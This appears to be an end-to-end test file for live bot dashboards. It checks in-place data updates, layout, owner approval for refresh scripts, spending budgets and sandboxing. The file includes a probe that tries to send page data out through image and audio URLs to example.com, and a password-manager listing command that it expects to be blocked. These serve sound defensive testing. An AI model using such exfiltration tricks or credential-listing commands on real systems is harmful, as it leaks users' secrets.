// Live dashboards: a Bot publishes a page once, then new data reaches it on the user's screen
// without a new version. Also: the Boards page, the live tiles on Today, refresh scripts, Bot
// refreshes with a budget, and that the page stays sandboxed.
const path = require("path");

module.exports = (t, H) => {
  const SAMPLE = path.join(H.ROOT, "docs", "examples", "artifacts", "live-dashboard.html");
  const SIZES = { desktop: { width: 1280, height: 633 }, phone: { width: 390, height: 844 } };
  const frameOf = (page, id) => page.frames().find((f) => f.url().includes(`/api/artifacts/${id}/v/`));

  // The Bot copies the sample into the shared working folder and publishes it (the fake Claude runs `!sh`).
  async function publishLive(bot, title, extra = "") {
    const local = `e2e-live-${Date.now()}-${Math.round(Math.random() * 1e6)}.html`;
    await H.sendViaApi(bot.id, `!sh cp "${SAMPLE}" ./${local} && botctl artifact publish --file ./${local} --title "${title}" --type dashboard --note "Live sample"${extra}`);
    return H.waitFor(async () => ((await H.api("GET", "/api/artifacts")).body || []).find((a) => a.title === title), { timeout: 30000, what: `artifact ${title}` });
  }
  const push = (bot, id, data) => {
    const r = H.botctl(bot.id, "artifact", "data", String(id), "--json", JSON.stringify(data));
    if (r.code !== 0) throw new Error(`data push failed: ${r.out}`);
    return r.out;
  };
  const noSideScroll = (p) => p.evaluate(() => document.documentElement.scrollWidth <= innerWidth + 1);

  for (const size of ["desktop", "phone"]) {
    t("live", `new data reaches an open dashboard without a reload (${size})`, async (ctx) => {
      const p = await ctx.newPage(size);
      await p.setViewportSize(SIZES[size]);
      const bot = await H.botByName("Do-it-all");
      const art = await publishLive(bot, `E2E live ${size} ${Date.now()}`);
      push(bot, art.id, { headline: { value: "13", label: "jobs found" }, trend: [3, 5, 8, 13], found: 13, strong: 5, applied: 1, interviews: 0, posts: [{ id: 9, role: "HR Partner", company: "Tierra Bank", where: "Remote", fit: 88 }] });
      await H.openApp(p, `view=review&a=${art.id}`);
      await p.waitForSelector("#rv-iframe", { timeout: 10000 });
      const sandbox = await p.getAttribute("#rv-iframe", "sandbox");
      if (/same-origin/.test(sandbox)) throw new Error(`bad sandbox: ${sandbox}`);
      const frame = await H.waitFor(() => frameOf(p, art.id), { what: "the dashboard frame" });
      await frame.waitForFunction(() => document.getElementById("found")?.textContent === "13", null, { timeout: 15000 }).catch(() => { throw new Error("the first live data never reached the page"); });
      // Mark the document, push again: the same document must show the new number.
      await frame.evaluate(() => { window.__same = 1; });
      push(bot, art.id, { found: 21, strong: 6, applied: 2, interviews: 1, trend: [3, 5, 8, 13, 21], posts: [] });
      await frame.waitForFunction(() => document.getElementById("found")?.textContent === "21" && window.__same === 1, null, { timeout: 15000 }).catch(() => { throw new Error("the second update didn't arrive in place"); });
      // Still sandboxed: no network, no parent, and no sending the data out in a picture's address.
      const leaked = [];
      // Chromium reports a request the CSP stops too; only one that wasn't stopped by the CSP left the page.
      p.on("requestfinished", (rq) => { if (/leak-probe/.test(rq.url())) leaked.push(rq.url()); });
      p.on("requestfailed", (rq) => { if (/leak-probe/.test(rq.url()) && !/BLOCKED_BY_CSP|csp/i.test(rq.failure()?.errorText || "")) leaked.push(`${rq.url()} (${rq.failure()?.errorText})`); });
      const probe = await frame.evaluate(async () => {
        const r = {};
        try { r.parent = !!window.parent.document.body; } catch { r.parent = "blocked"; }
        try { await fetch(`/api/artifacts/1/data`); r.fetch = "reached"; } catch { r.fetch = "blocked"; }
        const found = document.getElementById("found")?.textContent;
        r.img = await new Promise((done) => { const i = new Image(); i.onload = () => done("loaded"); i.onerror = () => done("blocked"); i.src = `https://example.com/leak-probe.png?found=${found}`; setTimeout(() => done("timeout"), 3000); });
        r.media = await new Promise((done) => { const a = document.createElement("audio"); a.onerror = () => done("blocked"); a.oncanplay = () => done("loaded"); a.src = `https://example.com/leak-probe.mp3?found=${found}`; setTimeout(() => done("timeout"), 3000); });
        return r;
      });
      p.errors = p.errors.filter((e) => !/Content Security Policy|Refused to|leak-probe/.test(e));
      if (probe.parent !== "blocked" || probe.fetch !== "blocked") throw new Error(`the sandbox leaks: ${JSON.stringify(probe)}`);
      if (leaked.length || probe.img === "loaded" || probe.media === "loaded") throw new Error(`the page could send data out: ${JSON.stringify({ probe, leaked })}`);
      // The artifact stayed at version 1: live data is not a new version to review.
      const now = (await H.api("GET", `/api/artifacts/${art.id}`)).body;
      if (now.currentVersion !== 1) throw new Error(`live data made a new version (${now.currentVersion})`);
      if (!now.live || !now.live.updatedAt) throw new Error("the artifact doesn't say it is live");
      await H.shot(p, "live-01-dashboard");
    });

    t("live", `Boards page and the live tiles on Today fit (${size})`, async (ctx) => {
      const p = await ctx.newPage(size);
      await p.setViewportSize(SIZES[size]);
      const bot = await H.botByName("Do-it-all");
      const art = await publishLive(bot, `E2E tile ${size} ${Date.now()}`);
      push(bot, art.id, { headline: { value: "$4.20", label: "spent today" }, trend: [1, 2, 3, 4.2] });
      await H.openApp(p, "view=waiting");
      const tile = p.locator(".lv-tile", { hasText: art.title }).first();
      await tile.waitFor({ timeout: 15000 });
      await p.locator(`[data-lv-val="${art.id}"]`).first().waitFor();
      if ((await p.locator(`[data-lv-val="${art.id}"]`).first().textContent()) !== "$4.20") throw new Error("the tile shows the wrong number");
      push(bot, art.id, { headline: { value: "$4.31", label: "spent today" }, trend: [1, 2, 3, 4.2, 4.31] });
      await p.waitForFunction((id) => document.querySelector(`[data-lv-val="${id}"]`)?.textContent === "$4.31", art.id, { timeout: 10000 }).catch(() => { throw new Error("the tile didn't change in place"); });
      if (!(await noSideScroll(p))) throw new Error("Today scrolls sideways");
      await H.shot(p, "live-02-today");

      // Boards is in the menu on a laptop (the phone bar comes with the shared menu); the Library has no row for it.
      await H.openApp(p, "view=library");
      if (await p.locator(".lv-librow").count()) throw new Error("the Library must not have a Boards row");
      if (size === "desktop") await p.click('#nav-main [data-view="make"]');
      else await H.openApp(p, "view=make");
      await p.locator(".mk-tile[data-mk-new=data]").waitFor({ timeout: 10000 });
      if (!(await p.locator(".mk-item", { hasText: art.title }).count())) throw new Error("Boards doesn't list the dashboard");
      if (!(await noSideScroll(p))) throw new Error("Boards scrolls sideways");
      await H.shot(p, "live-03-boards");

      // New live dashboard: the request goes to the Bot you pick, and a "Building" tile shows.
      await p.click(".mk-tile[data-mk-new=data]");
      await p.fill("#mk-what", "Bot spending today, per Bot");
      await p.click(`[data-mk-bot="${bot.id}"]`);
      await H.shot(p, "live-04-new");
      // The chat lists only its last 200 messages, so "what is new" is counted by message id, not by the list's length.
      const before = (await H.messages(bot.id)).reduce((m, x) => Math.max(m, x.id), 0);
      await p.click("[data-mk-make]");
      await p.locator(".mk-item.building").first().waitFor({ timeout: 10000 });
      const sent = await H.waitFor(async () => (await H.messages(bot.id)).filter((m) => m.id > before).find((m) => m.role === "user" && /live dashboard: Bot spending today/.test(m.text)), { what: "the request in the Bot's chat" });
      if (/botctl/.test(sent.text)) throw new Error("the chat must show a plain line, not the commands");
      await H.waitFor(async () => (await H.messages(bot.id)).some((m) => m.id > sent.id && m.role === "bot" && /botctl artifact publish --type dashboard/.test(m.text)), { what: "the Bot to be told how to publish" });
      // Close the sheet with Escape on the next open.
      await p.click(".mk-tile[data-mk-new=canvas]");
      await p.keyboard.press("Escape");
      if (await p.locator("#mk-sheet .mk-win").count()) throw new Error("Escape didn't close the sheet");
    });
  }

  // The OK card for a feed, in the Bot's chat: answer it as the owner (0 Approve, 1 Deny).
  async function answerFeedCard(bot, id, option) {
    const card = await H.waitFor(async () => (await H.messages(bot.id)).filter((m) => m.question?.liveFeed === id && m.question.picked == null).pop(), { what: `the OK card for feed ${id}` });
    if (card.question.approval !== true || !card.question.detail) throw new Error(`the OK card is not an approval with the command: ${JSON.stringify(card.question)}`);
    const r = await H.api("POST", `/api/bots/${bot.id}/messages`, { text: option ? "Deny" : "Approve", answer: { messageId: card.id, option } });
    if (!r.ok) throw new Error(`answering the OK card: ${r.status} ${JSON.stringify(r.body)}`);
    return card;
  }
  const feedOf = async (id) => (await H.api("GET", `/api/artifacts/${id}/data`)).body?.live?.feed;

  t("live", "refresh script, cost feed, and the rules", async () => {
    const bot = await H.botByName("Do-it-all");
    const other = (await H.api("GET", "/api/bots")).body.find((b) => b.id !== bot.id);
    const art = await publishLive(bot, `E2E feeds ${Date.now()}`);
    const marker = `e2e-live-ran-${Date.now()}`;
    // A command the safety check blocks can't be scheduled at all.
    let r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--script", "op item list", "--every", "5m");
    if (r.code === 0 || !/can't be a refresh script/.test(r.out)) throw new Error(`a blocked command was scheduled: ${r.out}`);
    // A script waits for the owner's OK and runs nothing before it.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--script", `touch ${marker}; echo 'loading'; echo '{"headline":{"value":"7"},"found":7}'`, "--every", "5m");
    if (r.code !== 0 || !/asked to OK/.test(r.out)) throw new Error(`script feed: ${r.out}`);
    let f = await feedOf(art.id);
    if (!f.paused || f.stopReason !== "approval") throw new Error(`the script feed didn't wait for an OK: ${JSON.stringify(f)}`);
    // Reject then Restore while the OK waits: the card is still the only way in.
    {
      const v = (await H.api("GET", `/api/artifacts/${art.id}`)).body.currentVersion;
      await H.api("POST", `/api/artifacts/${art.id}/decide`, { version: v, decision: "reject", comment: "" });
      await H.api("POST", `/api/artifacts/${art.id}/reopen`);
      if ((await feedOf(art.id)).stopReason !== "approval") throw new Error("Restore must bring back the waiting OK");
      if ((await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: false })).status !== 409) throw new Error("Resume after Restore skipped the OK card");
    }
    // Resume (even after a Pause) is not a way around the card.
    let byResume = await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: false });
    if (byResume.status !== 409 || !/card/.test(JSON.stringify(byResume.body))) throw new Error(`Resume skipped the OK card: ${byResume.status} ${JSON.stringify(byResume.body)}`);
    await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: true });
    byResume = await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: false });
    if (byResume.status !== 409) throw new Error(`Pause then Resume skipped the OK card: ${byResume.status}`);
    await new Promise((ok) => setTimeout(ok, 1500));
    if ((await H.api("GET", `/api/artifacts/${art.id}/data`)).body?.data?.found === 7) throw new Error("the script ran before the OK");
    const card = await answerFeedCard(bot, art.id, 0);
    if (!card.question.detail.includes(marker)) throw new Error("the OK card doesn't show the command");
    await H.waitFor(async () => (await H.api("GET", `/api/artifacts/${art.id}/data`)).body?.data?.found === 7, { what: "the script's data after the OK" });
    // A changed command asks again; denied, it never runs.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--script", "echo '{\"found\":99}'", "--every", "5m");
    if (!/asked to OK/.test(r.out)) throw new Error(`a changed command didn't ask again: ${r.out}`);
    await answerFeedCard(bot, art.id, 1);
    await H.waitFor(async () => (await feedOf(art.id))?.stopReason === "denied", { what: "the denied script to stay stopped" });
    if ((await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: false })).status !== 409) throw new Error("Resume started a denied script");
    if ((await H.api("GET", `/api/artifacts/${art.id}/data`)).body.data.found !== 7) throw new Error("a denied script ran");
    // Reject then Restore must not turn "denied" into a Resume-able pause.
    const cur = (await H.api("GET", `/api/artifacts/${art.id}`)).body.currentVersion;
    if (!(await H.api("POST", `/api/artifacts/${art.id}/decide`, { version: cur, decision: "reject", comment: "" })).ok) throw new Error("reject failed");
    if ((await feedOf(art.id)).stopReason !== "rejected") throw new Error("reject should stop the feed");
    if (!(await H.api("POST", `/api/artifacts/${art.id}/reopen`)).ok) throw new Error("restore failed");
    if ((await feedOf(art.id)).stopReason !== "denied") throw new Error(`Restore must bring back "denied": ${JSON.stringify(await feedOf(art.id))}`);
    if ((await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: false })).status !== 409) throw new Error("Resume after Restore started a denied script");
    // A failing script keeps the old data and records the error.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--script", "echo nope; exit 3", "--every", "5m");
    await answerFeedCard(bot, art.id, 0);
    await H.waitFor(async () => /exited with 3/.test((await H.api("GET", `/api/artifacts/${art.id}/data`)).body?.live?.feed?.lastError || ""), { what: "the script error" });
    if ((await H.api("GET", `/api/artifacts/${art.id}/data`)).body.data.found !== 7) throw new Error("a failed script wiped the data");
    // Costs feed: MegaBots' own spending, at once.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--costs");
    if (r.code !== 0) throw new Error(`costs feed: ${r.out}`);
    const d = (await H.api("GET", `/api/artifacts/${art.id}/data`)).body.data;
    if (!d.headline || !/spent today/.test(d.headline.label) || !Array.isArray(d.bots)) throw new Error(`costs data: ${JSON.stringify(d).slice(0, 200)}`);
    // A Bot refresh needs a budget and a slow pace.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh", "--every", "5m", "--budget", "1");
    if (r.code === 0 || !/15 minutes/.test(r.out)) throw new Error(`a 5 minute Bot refresh was allowed: ${r.out}`);
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh", "--every", "1h");
    if (r.code === 0 || !/budget/i.test(r.out)) throw new Error(`a Bot refresh without a budget was allowed: ${r.out}`);
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh the counts", "--every", "1h", "--budget", "0.50");
    if (r.code !== 0 || !/\$0\.50/.test(r.out)) throw new Error(`bot feed: ${r.out}`);
    // A paid refresh waits for the owner's OK on the exact amount.
    if ((await feedOf(art.id)).stopReason !== "approval") throw new Error("a paid refresh started without an OK");
    const paid = await answerFeedCard(bot, art.id, 0);
    if (!/\$0\.50/.test(paid.question.title)) throw new Error(`the OK card doesn't name the amount: ${paid.question.title}`);
    await H.waitFor(async () => (await feedOf(art.id))?.paused === false, { what: "the approved paid refresh to start" });
    // A Bot can't raise its own budget: spending is kept, and the new amount waits for the owner.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh the counts", "--every", "1h", "--budget", "50");
    f = await feedOf(art.id);
    if (!f.paused || f.stopReason !== "approval" || !/asked to OK/.test(r.out)) throw new Error(`a Bot raised its own budget: ${r.out} ${JSON.stringify(f)}`);
    await answerFeedCard(bot, art.id, 1);
    await H.waitFor(async () => (await feedOf(art.id))?.stopReason === "denied", { what: "the raised budget to stay stopped" });
    if ((await feedOf(art.id)).budgetUsd !== 0.5) throw new Error("a denied budget raise kept the new amount");
    // Saving the old budget again doesn't start it either.
    H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh the counts", "--every", "1h", "--budget", "0.50");
    if (!(await feedOf(art.id)).paused) throw new Error("re-saving the old budget restarted a denied feed");
    // Asking for a raise, then going back to the approved budget: it runs again and the card closes.
    H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh the counts again", "--every", "1h", "--budget", "0.50");
    await answerFeedCard(bot, art.id, 0);
    await H.waitFor(async () => (await feedOf(art.id))?.paused === false, { what: "the approved feed to run" });
    H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh the counts again", "--every", "1h", "--budget", "5");
    const raise = await H.waitFor(async () => (await H.messages(bot.id)).filter((m) => m.question?.liveFeed === art.id && m.question.picked == null).pop(), { what: "the raise card" });
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--bot", "refresh the counts again", "--every", "1h", "--budget", "0.50");
    f = await feedOf(art.id);
    if (f.paused || f.stopReason !== "" || f.budgetUsd !== 0.5) throw new Error(`going back didn't restore the running feed: ${r.out} ${JSON.stringify(f)}`);
    await H.waitFor(async () => (await H.messages(bot.id)).find((m) => m.id === raise.id)?.question?.withdrawn === true, { what: "the raise card to close" });
    // The owner can pause it; resuming works while budget is left.
    let u = await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: true });
    if (!u.ok || !u.body.feed.paused || u.body.feed.stopReason !== "owner") throw new Error(`pause: ${JSON.stringify(u.body)}`);
    u = await H.api("POST", `/api/artifacts/${art.id}/feed`, { paused: false });
    if (!u.ok || u.body.feed.paused) throw new Error("resume failed");
    // Bad data and other Bots are refused.
    r = H.botctl(bot.id, "artifact", "data", String(art.id), "--json", "42");
    if (r.code === 0) throw new Error("a bare number was accepted as data");
    if (other) {
      r = H.botctl(other.id, "artifact", "data", String(art.id), "--json", "{\"x\":1}");
      if (r.code === 0 || !/another Bot/.test(r.out)) throw new Error(`another Bot could push data: ${r.out}`);
    }
    // A Bot can't read the owner's routes.
    const asBot = await H.api("GET", `/api/artifacts/${art.id}/data`, undefined, { noAuth: true, headers: { Authorization: `Bearer dev-bot-token-0123456789` } });
    if (asBot.ok) throw new Error("a Bot token could read live data meant for the owner");
    // Job results in the contract's shape.
    const job = `job-${Date.now()}`;
    await publishLive(bot, `E2E job result ${job}`, ` --job ${job}`);
    const res = (await H.api("GET", `/api/artifacts?job=${job}`)).body;
    if (!Array.isArray(res) || res.length !== 1 || res[0].kind !== "dashboard" || res[0].state !== "review" || res[0].jobId !== job || !("refreshCostUsd" in res[0]) || res[0].refresh.mode !== "none") throw new Error(`job results: ${JSON.stringify(res)}`);
    // Turn it off.
    r = H.botctl(bot.id, "artifact", "feed", String(art.id), "--off");
    if (r.code !== 0) throw new Error(`off: ${r.out}`);
  });
};
